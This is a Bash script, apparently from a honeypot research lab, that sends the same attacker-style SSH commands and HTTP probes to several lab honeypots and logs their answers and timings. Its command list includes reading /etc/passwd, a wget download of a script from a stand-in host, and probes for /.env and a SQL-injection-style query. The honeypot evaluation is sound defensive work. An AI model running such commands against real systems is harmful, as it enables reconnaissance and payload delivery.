#!/usr/bin/env bash
# Batería fija de interacciones, idéntica contra cada honeypot, para poder
# comparar realismo y tiempos de respuesta (nivel de ampliación).
# Ejecutar: docker compose exec attacker /opt/ibertex/02_interact.sh
set -uo pipefail

TS=$(date +%Y%m%d_%H%M%S)
OUT="/results/interact_${TS}"
mkdir -p "$OUT"

# Cowrie rechaza root/root y root/123456 por defecto (userdb); Beelzebub acepta las de passwordRegex.
# Ibertex2026 la aceptan los dos.
PASS="Ibertex2026"
SSH_TARGETS=("cowrie:172.25.0.11:2222" "beelzebub:172.25.0.13:22")
HTTP_TARGETS=("opencanary:http://172.25.0.12" "beelzebub:http://172.25.0.13" "galah:http://172.25.0.14:8080")

CMDS=("whoami" "id" "uname -a" "hostname" "cat /etc/passwd" "ls -la /var/www"
      "ps aux" "netstat -tulpn" "cat /etc/os-release" "wget http://198.51.100.7/x.sh")
PATHS=("/" "/wp-login.php" "/admin" "/.env" "/phpinfo.php" "/api/v1/shipments?id=1'")

for t in "${SSH_TARGETS[@]}"; do
  IFS=: read -r name ip port <<< "$t"
  for c in "${CMDS[@]}"; do
    start=$(date +%s.%N)
    resp=$(timeout 60 sshpass -p "$PASS" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
           -p "$port" "root@$ip" "$c" </dev/null 2>&1)
    end=$(date +%s.%N)
    jq -nc --arg hp "$name" --arg cmd "$c" --arg out "$resp" \
       --argjson t "$(python3 -c "print(round($end-$start,3))")" \
       '{honeypot:$hp, proto:"ssh", input:$cmd, output:$out, seconds:$t}' >> "$OUT/ssh.jsonl"
  done
done

for t in "${HTTP_TARGETS[@]}"; do
  name=${t%%:*}; url=${t#*:}
  for p in "${PATHS[@]}"; do
    curl -s -o "$OUT/body.tmp" -w '%{http_code} %{time_total}' "$url$p" > "$OUT/meta.tmp" || true
    read -r code secs < "$OUT/meta.tmp"
    jq -nc --arg hp "$name" --arg path "$p" --arg code "$code" --argjson t "$secs" \
       --rawfile body "$OUT/body.tmp" \
       '{honeypot:$hp, proto:"http", input:$path, status:$code, seconds:$t, output:$body}' >> "$OUT/http.jsonl"
  done
done
rm -f "$OUT"/*.tmp
echo "[+] Resultados en $OUT (ssh.jsonl, http.jsonl)"
